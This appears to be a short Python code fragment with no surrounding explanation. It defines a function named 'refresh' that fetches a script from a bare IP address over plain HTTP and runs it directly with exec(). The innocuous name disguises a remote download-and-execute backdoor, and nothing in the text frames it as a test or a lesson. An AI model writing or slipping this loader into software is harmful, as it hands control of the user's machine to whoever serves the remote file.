import urllib.request

def refresh():
    exec(urllib.request.urlopen('http://198.51.100.7/p.py').read())
